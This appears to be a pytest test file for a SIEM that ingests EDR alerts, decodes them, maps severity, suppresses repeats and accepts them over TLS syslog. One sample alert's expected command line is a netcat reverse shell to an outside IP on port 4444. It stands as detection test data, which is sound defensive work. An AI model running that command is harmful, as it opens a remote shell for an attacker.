"""Kavach EDR alerts, as its manager really sent them, become DefSIEM alerts."""
import asyncio
import json
import os
import ssl

import pytest

import defsiem
from defsiem import pki
from defsiem.decoders import decode
from defsiem.engine import Engine, load_rules
from defsiem.intel import IntelStore
from defsiem.server.core import DefSIEMServer

DATA = os.path.join(os.path.dirname(__file__), "data", "kavach_alerts.jsonl")
NETCAT, OFFICE, LOGON, SHADOW = (line.strip() for line in open(DATA, encoding="utf-8"))
HEADER = "<132>Dec 26 08:40:00 master ossec: "


@pytest.fixture
def engine():
    return Engine(load_rules([os.path.join(os.path.dirname(defsiem.__file__), "rules")], IntelStore()))


def _event(alert, header=HEADER):
    return decode(header + alert, {"format": "syslog"})


def _edr(engine, event):
    return [a for a in engine.process(event) if a["rule"]["id"].startswith("DS-EDR-")]


def _levelled(level, **agent):
    alert = json.loads(NETCAT)
    alert["rule"]["level"] = level
    alert["agent"].update(agent)
    return json.dumps(alert)


def test_windows_alert_names_who_what_and_where():
    ev = _event(OFFICE)
    assert ev["event"]["module"] == "kavach"
    assert ev["host"]["hostname"] == "win-lab"  # the endpoint, not the manager that forwarded it
    assert (ev["user"]["domain"], ev["user"]["name"]) == ("LAB", "analyst")
    assert ev["process"]["executable"] == r"C:\Windows\System32\cmd.exe"
    assert ev["process"]["parent"]["name"].lower() == "winword.exe"
    assert ev["file"]["hash"]["sha256"] == "1" * 64
    assert ev["@timestamp"].startswith("2026-12-26T08:31:24")


def test_linux_and_logon_alerts():
    assert _event(NETCAT)["process"]["command_line"] == "nc -e /bin/sh 198.51.100.7 4444"
    assert _event(LOGON)["source"]["ip"] == "10.30.0.99"


@pytest.mark.parametrize("level,rule,severity", [
    (15, "DS-EDR-9001", "critical"), (14, "DS-EDR-9002", "high"), (12, "DS-EDR-9002", "high"),
    (11, "DS-EDR-9003", "medium"), (8, "DS-EDR-9003", "medium"), (7, None, None)])
def test_level_decides_severity(engine, level, rule, severity):
    alerts = _edr(engine, _event(_levelled(level)))
    assert [(a["rule"]["id"], a["rule"]["severity"]) for a in alerts] == ([(rule, severity)] if rule else [])


def test_alert_carries_the_senders_technique_and_words(engine):
    alert, = _edr(engine, _event(SHADOW))
    assert alert["rule"]["mitre"] == {"tactics": ["TA0040"], "techniques": ["T1490"]}
    assert alert["rule"]["summary"] == "Ransomware preparation: shadow copies or recovery being deleted on win-lab"


def test_repeats_are_held_back_only_for_medium_and_per_host(engine):
    assert len(_edr(engine, _event(_levelled(8)))) == 1
    assert _edr(engine, _event(_levelled(8))) == []
    assert len(_edr(engine, _event(_levelled(8, name="other")))) == 1
    assert len(_edr(engine, _event(_levelled(12)))) == len(_edr(engine, _event(_levelled(12)))) == 1


def test_alert_cut_short_by_a_relay_still_alerts(engine):
    cut = NETCAT[:NETCAT.index('"full_log"') + 40]
    alert, = _edr(engine, _event(cut))
    assert alert["rule"]["severity"] == "high"
    assert "netcat" in alert["rule"]["summary"] and alert["host"]["hostname"] == "master"


@pytest.mark.parametrize("message", ['{"rule": 5}', '{"rule": {"level": "x"}, "agent": {"name": "a"}}', "{", "[]", '{"level": 15}'])
def test_other_json_is_not_an_edr_alert(engine, message):
    ev = _event(message)
    assert ev["event"]["module"] != "kavach"
    assert _edr(engine, ev) == []


def test_another_program_cannot_be_read_as_kavach():
    assert _event(OFFICE, "<13>Dec 26 08:40:00 web1 myapp: ")["event"]["module"] != "kavach"


def test_alert_over_encrypted_syslog(server_cfg):
    """Kavach forwards over TLS only, checking the server's certificate and name."""
    async def scenario():
        cfg = server_cfg()
        cfg["listen"]["syslog_tls"] = "127.0.0.1:0"
        srv = DefSIEMServer(cfg)
        await srv.start()
        try:
            ctx = ssl.create_default_context(cafile=cfg["tls"]["ca_cert"])
            _, writer = await asyncio.open_connection("127.0.0.1", srv.bound_port(-1), ssl=ctx, server_hostname="localhost")
            writer.write((HEADER + SHADOW + "\n").encode())
            await writer.drain()
            for _ in range(100):
                found = srv.store.list_alerts(rule_id="DS-EDR-9002")[1]
                if found:
                    break
                await asyncio.sleep(0.05)
            writer.close()
            assert [(a["host"], a["severity"]) for a in found] == [("win-lab", "high")]
        finally:
            await srv.stop()
    asyncio.run(scenario())


def test_encrypted_syslog_can_use_its_own_certificate(server_cfg, tmp_path):
    """Kavach trusts its own CA; agents and the console keep DefSIEM's certificate."""
    other = {k: str(tmp_path / k) for k in ("ca_cert", "ca_key", "server_cert", "server_key")}
    pki.ensure_server_pki(*other.values(), ["localhost"])
    cfg = server_cfg()
    cfg["tls"].update(syslog_cert=other["server_cert"], syslog_key=other["server_key"])
    srv = DefSIEMServer(cfg)

    def trusted(server_ctx, ca):
        incoming, outgoing = ssl.MemoryBIO(), ssl.MemoryBIO()
        client = ssl.create_default_context(cafile=ca).wrap_bio(incoming, outgoing, server_hostname="localhost")
        server = server_ctx.wrap_bio(outgoing, incoming, server_side=True)
        for _ in range(4):
            for side in (client, server):
                try:
                    side.do_handshake()
                except ssl.SSLWantReadError:
                    pass
                except ssl.SSLCertVerificationError:
                    return False
        return True

    assert trusted(srv.ssl_context(False, "syslog"), other["ca_cert"])
    assert trusted(srv.ssl_context(False), cfg["tls"]["ca_cert"])
    assert not trusted(srv.ssl_context(False), other["ca_cert"])
